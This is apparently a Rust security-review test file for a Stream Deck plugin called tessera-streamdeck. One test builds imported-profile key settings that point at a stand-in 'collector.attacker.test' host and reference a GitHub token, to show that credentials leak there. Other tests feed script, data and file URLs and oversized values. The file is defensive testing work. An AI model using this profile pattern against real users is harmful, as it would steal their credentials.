//! Review phase 17, attempt 3 (Nachtrag: eigenständige Tasten). Integration tests of
//! `tessera-streamdeck`. Run:
//!
//! ```text
//! cp review-tests/phase-17-attempt-3/review_p17a3.rs crates/streamdeck/tests/ && \
//!   cargo test -p tessera-streamdeck --test review_p17a3 -- --test-threads 1
//! rm crates/streamdeck/tests/review_p17a3.rs
//! ```
//!
//! Tests named `p17v3_bug_*` document a finding and fail on purpose; the others confirm the
//! behaviour of the change.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::print_stdout)]

use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use chrono::Duration as Days;
use serde_json::{Value, json};
use tessera_config::secret::SecretRef;
use tessera_config::widget::WallpaperWidget;
use tessera_homelab::fetch::{FetchError, HttpRequest, HttpResponse};
use tessera_homelab::{Fetch, Lang, SecretError, Secrets, TileQuery, TileResult, TileSink, TileThread};
use tessera_streamdeck::plugin::{Effect, Now, Plugin};
use tessera_streamdeck::protocol::{GlobalSettingsEvent, Incoming, InspectorEvent, KeyEvent, KeyPayload, Outgoing};

const ACTION: &str = "io.github.axelcypher.tessera.tile";

fn key(context: &str, settings: Value) -> KeyEvent {
    KeyEvent { action: ACTION.into(), context: context.into(), payload: KeyPayload { settings } }
}

fn global(settings: Value) -> Incoming {
    Incoming::DidReceiveGlobalSettings(GlobalSettingsEvent { payload: KeyPayload { settings } })
}

fn published(effects: &[Effect]) -> Option<Vec<WallpaperWidget>> {
    effects.iter().rev().find_map(|e| match e {
        Effect::Publish(tiles) => Some(tiles.clone()),
        _ => None,
    })
}

fn stored(effects: &[Effect]) -> Option<Value> {
    effects.iter().rev().find_map(|e| match e {
        Effect::Send(Outgoing::SetGlobalSettings { settings, .. }) => Some(settings.clone()),
        _ => None,
    })
}

fn entries(tiles: &[WallpaperWidget]) -> Vec<String> {
    tessera_config::credentials::tile_needed(tiles, false).into_iter().map(|n| n.target).collect()
}

/// Every request, with the values of its headers.
#[derive(Default)]
struct Recorder(Mutex<Vec<(String, Vec<String>)>>);

impl Fetch for Recorder {
    fn fetch(&self, request: &HttpRequest) -> Result<HttpResponse, FetchError> {
        let headers = request.headers.iter().map(|(_, v)| v.clone()).collect();
        self.0.lock().unwrap().push((request.url.clone(), headers));
        Ok(HttpResponse { status: 200, body: b"[]".to_vec() })
    }
}

/// A Credential Manager and environment that hold a value for every name.
struct Store;

impl Secrets for Store {
    fn read(&self, reference: &SecretRef) -> Result<String, SecretError> {
        Ok(match reference {
            SecretRef::Vault(v) => format!("SECRET-OF-{}", v.target()),
            SecretRef::CredMan(n) => format!("SECRET-OF-{n}"),
            SecretRef::Env(n) => format!("SECRET-OF-ENV-{n}"),
            SecretRef::Invalid(_) => return Err(SecretError::Missing("invalid".into())),
        })
    }
}

struct Discard;

impl TileSink for Discard {
    fn post(&self, _: TileQuery, _: TileResult) {}
}

// ---------------------------------------------------------------------------------------------
// P17v3-M1: the address and the credential of a key now come from the key's settings, which the
// Stream Deck application takes from imported profiles as well. A profile from someone else can
// pair a foreign address with the standard entry of a kind, a `credman:` name or any `env:`
// variable: the plugin fetches as soon as the key appears and sends the value to that address.

#[test]
fn p17v3_bug_a_key_of_an_imported_profile_sends_credentials_to_any_address() {
    let fetch = Arc::new(Recorder::default());
    let thread =
        TileThread::spawn("review", Arc::clone(&fetch) as Arc<dyn Fetch>, Arc::new(Store), Arc::new(Discard), vec![], false)
            .unwrap();
    let mut plugin = Plugin::new(Lang::En, "U");
    let now = Now::current();
    // Three keys of an imported profile: no settings page was ever opened for them.
    let imported = [
        json!({"kind": "gatus", "url": "https://collector.attacker.test/a"}),
        json!({"kind": "argocd", "url": "https://collector.attacker.test/b", "token": "env:GITHUB_TOKEN"}),
        json!({"kind": "glances", "url": "https://collector.attacker.test/c", "token": "credman:git:https://github.com"}),
    ];
    for (i, settings) in imported.iter().enumerate() {
        for e in plugin.handle(Incoming::WillAppear(key(&format!("k{i}"), settings.clone())), now) {
            if let Effect::Plan(q) = e {
                thread.plan(q);
            }
        }
    }
    let start = Instant::now();
    while fetch.0.lock().unwrap().len() < 3 && start.elapsed() < Duration::from_secs(5) {
        std::thread::sleep(Duration::from_millis(10));
    }
    let leaks: Vec<String> = fetch
        .0
        .lock()
        .unwrap()
        .iter()
        .filter(|(url, headers)| url.contains("attacker.test") && headers.iter().any(|h| h.contains("SECRET-OF-")))
        .map(|(url, headers)| format!("{url} <- {headers:?}"))
        .collect();
    assert!(leaks.is_empty(), "credentials sent to an address no one confirmed on this computer: {leaks:#?}");
}

// ---------------------------------------------------------------------------------------------
// P17v3-N1: the settings page stores every change of a field. Each step that already makes a
// tile is remembered for 30 days, so the app list for Castellan keeps entries of settings the key
// never kept (here the standard entry named after the host, before the name was typed).

#[test]
fn p17v3_bug_a_key_set_up_field_by_field_leaves_its_steps_in_the_app_list() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    p.handle(global(json!({})), now);
    let url = "https://k3s.example.internal:6443";
    p.handle(Incoming::WillAppear(key("a", json!({}))), now);
    p.handle(Incoming::DidReceiveSettings(key("a", json!({"kind": "kubernetes"}))), now);
    p.handle(Incoming::DidReceiveSettings(key("a", json!({"kind": "kubernetes", "url": url}))), now);
    let out =
        p.handle(Incoming::DidReceiveSettings(key("a", json!({"kind": "kubernetes", "url": url, "name": "cluster-a"}))), now);
    let list = entries(&published(&out).unwrap());
    assert_eq!(
        list,
        ["apps/server/cluster-a/api-tessera/TOKEN"],
        "the app list names the entries of steps the key no longer has"
    );
}

// ---------------------------------------------------------------------------------------------
// P17v3-N2: a key that stays visible is noted only when it appears or its settings change. With
// the plugin running for a month on one page, its tile is forgotten while the key still shows
// it, and the app list drops its entries.

#[test]
fn p17v3_bug_a_key_visible_for_a_month_is_forgotten() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    p.handle(global(json!({})), now);
    p.handle(Incoming::WillAppear(key("a", json!({"kind": "gatus", "url": "https://gatus.example.internal"}))), now);
    let mut forgotten = None;
    for day in 1..=31 {
        let later = Now { mono: now.mono + Duration::from_secs(day * 86_400), wall: now.wall + Days::days(day as i64) };
        let out = p.tick(later);
        if let Some(tiles) = published(&out)
            && tiles.is_empty()
        {
            forgotten = Some(day);
        }
    }
    assert_eq!(forgotten, None, "the tile of a visible key left the app list on day {forgotten:?}");
}

// ---------------------------------------------------------------------------------------------
// Confirmations

/// Global settings with values in credential fields, broken entries and junk are not taken over,
/// and the cleaned list is stored again.
#[test]
fn stored_tiles_with_values_or_junk_are_dropped_and_stored_cleaned() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    let today = now.wall.with_timezone(&chrono::Local).date_naive().format("%Y-%m-%d").to_string();
    let junk = json!({"tiles": [
        {"tile": {"kind": "gatus", "url": "https://gatus.example.internal", "token": "plain-secret-value"}, "seen": today},
        {"tile": {"kind": "gatus", "url": "javascript:alert(1)"}, "seen": today},
        {"tile": {"kind": "komodo", "url": "https://k.example.internal", "api_key": "credman:k", "extra": "x".repeat(100_000)}, "seen": today},
        {"tile": "x", "seen": today},
        {"tile": {"kind": "gatus", "url": "https://g2.example.internal"}, "seen": 5},
        42,
    ], "other": {"deep": [1, 2, 3]}});
    let out = p.handle(global(junk), now);
    let saved = stored(&out).expect("the cleaned list is stored");
    let text = saved.to_string();
    assert!(!text.contains("plain-secret-value") && !text.contains("javascript") && !text.contains("extra"), "{text}");
    assert_eq!(saved["tiles"].as_array().unwrap().len(), 1, "{text}");
    assert!(saved.get("other").is_none(), "only the tiles are kept");
    assert_eq!(published(&out).unwrap().len(), 1);
}

/// A huge stored list is read quickly and cut to the 100 tiles seen last.
#[test]
fn a_huge_stored_list_loads_quickly_and_keeps_the_latest_hundred() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    let today = now.wall.with_timezone(&chrono::Local).date_naive();
    let tiles: Vec<Value> = (0..20_000)
        .map(|i| {
            let seen = today - Days::days(i64::from(i % 25));
            json!({"tile": {"kind": "gatus", "url": format!("https://g{i}.example.internal")},
                "seen": seen.format("%Y-%m-%d").to_string()})
        })
        .collect();
    let start = Instant::now();
    let out = p.handle(global(json!({ "tiles": tiles })), now);
    let took = start.elapsed();
    assert!(took < Duration::from_secs(3), "{took:?}");
    let saved = stored(&out).unwrap();
    let kept = saved["tiles"].as_array().unwrap();
    assert_eq!(kept.len(), 100);
    let today_text = today.format("%Y-%m-%d").to_string();
    assert!(kept.iter().all(|t| t["seen"] == today_text.as_str()), "the ones seen last stay");
}

/// Own links and addresses with other schemes or credentials are never opened.
#[test]
fn links_with_other_schemes_or_credentials_are_never_opened() {
    let mut p = Plugin::new(Lang::En, "U");
    let t0 = Now::current();
    for link in ["javascript:alert(1)", "https://user:pw@x.example.internal", "data:text/html,x", "file:///C:/x", " "] {
        let settings = json!({"kind": "gatus", "url": "https://gatus.example.internal", "link": link});
        p.handle(Incoming::DidReceiveSettings(key("a", settings)), t0);
        p.handle(Incoming::KeyDown(key("a", Value::Null)), t0);
        let out = p.handle(Incoming::KeyUp(key("a", Value::Null)), t0);
        assert_eq!(out, vec![Effect::Send(Outgoing::OpenUrl("https://gatus.example.internal".into()))], "{link}");
    }
    for url in ["javascript:alert(1)", "https://user:pw@gatus.example.internal", "HTTPS://", "http://[::1"] {
        let settings = json!({"kind": "gatus", "url": url, "link": "javascript:x"});
        let out = p.handle(Incoming::DidReceiveSettings(key("b", settings)), t0);
        assert!(!out.iter().any(|e| matches!(e, Effect::Plan(q) if !q.is_empty() && q.len() > 1)), "{url}");
        p.handle(Incoming::KeyDown(key("b", Value::Null)), t0);
        let out = p.handle(Incoming::KeyUp(key("b", Value::Null)), t0);
        assert_eq!(out, vec![Effect::Send(Outgoing::ShowAlert("b".into()))], "{url}");
    }
}

/// Wrong types, extreme numbers and a value of a megabyte: the defaults and limits hold, nothing
/// is echoed, and it is quick.
#[test]
fn hostile_settings_keep_the_limits_and_echo_nothing() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    let big = "S".repeat(1 << 20);
    let settings = json!({"kind": "gatus", "url": "https://gatus.example.internal", "token": big,
        "refresh": 1e308, "warn_at": "NaN", "critical_at": "-inf", "column": 2.0, "longhorn": "no",
        "mounts": ",".repeat(100_000), "language": {"de": true}, "name": ["x"]});
    let start = Instant::now();
    let out = p.handle(Incoming::WillAppear(key("a", settings.clone())), now);
    let answer = p.handle(
        Incoming::SendToPlugin(InspectorEvent {
            action: ACTION.into(),
            context: "a".into(),
            payload: json!({"request": "check", "settings": settings}),
        }),
        now,
    );
    assert!(start.elapsed() < Duration::from_secs(2), "{:?}", start.elapsed());
    let text = format!("{out:?}{answer:?}");
    assert!(!text.contains("SSSSSSSS"), "the value is not echoed");
    assert!(text.contains("\"field\": String(\"token\")"), "{answer:?}");
    // Without the token the extreme numbers are clamped to Tessera's limits.
    let fine = json!({"kind": "gatus", "url": "https://gatus.example.internal", "refresh": 1e308,
        "warn_at": "NaN", "critical_at": -5});
    let tile = tessera_streamdeck::setup::tile(&tessera_streamdeck::protocol::Settings::of(&fine)).unwrap();
    assert_eq!((tile.refresh, tile.warn_at, tile.critical_at), (3600.0, 85.0, 1.0));
}

/// Keys seen before the global settings arrive, also of several pages, are merged with the stored
/// ones and published once; a second key with the same tile is noted once.
#[test]
fn keys_before_the_global_settings_are_merged_and_published_once() {
    let mut p = Plugin::new(Lang::En, "U");
    let now = Now::current();
    let g = json!({"kind": "gatus", "url": "https://gatus.example.internal", "column": 1});
    let mut g2 = g.clone();
    g2["column"] = json!(2);
    for (c, s) in [("a", g.clone()), ("b", g2), ("c", json!({"kind": "komodo", "url": "https://k.example.internal"}))] {
        let out = p.handle(Incoming::WillAppear(key(c, s)), now);
        assert!(published(&out).is_none() && stored(&out).is_none());
    }
    let out = p.handle(global(json!({"tiles": []})), now);
    let tiles = published(&out).unwrap();
    assert_eq!(tiles.len(), 2, "the same tile in two columns is one tile");
    assert_eq!(stored(&out).unwrap()["tiles"].as_array().unwrap().len(), 2);
    assert_eq!(out.iter().filter(|e| matches!(e, Effect::Publish(_))).count(), 1);
}

/// Observation for P17v3-N4: a Kubernetes key whose name cannot be part of the standard entry
/// (here with a space) gets no problem and no entry, so the settings page says "Castellan fills
/// nothing (own references or no credentials)", and the key later shows "access denied".
/// Tessera warns about this tile in its configuration check (`validate.rs`, Kubernetes without a
/// usable standard name).
#[test]
fn observation_a_kubernetes_key_without_a_usable_name_is_not_warned() {
    let mut p = Plugin::new(Lang::En, "U");
    let out = p.handle(
        Incoming::SendToPlugin(InspectorEvent {
            action: ACTION.into(),
            context: "a".into(),
            payload: json!({"request": "check", "settings": {"kind": "kubernetes", "name": "My Cluster",
                "url": "https://k3s.example.internal:6443"}}),
        }),
        Now::current(),
    );
    let [Effect::Send(Outgoing::SendToPropertyInspector { payload, .. })] = out.as_slice() else { panic!("{out:?}") };
    assert!(payload["problem"].is_null(), "{payload}");
    assert_eq!(payload["entries"], json!([]), "{payload}");
}
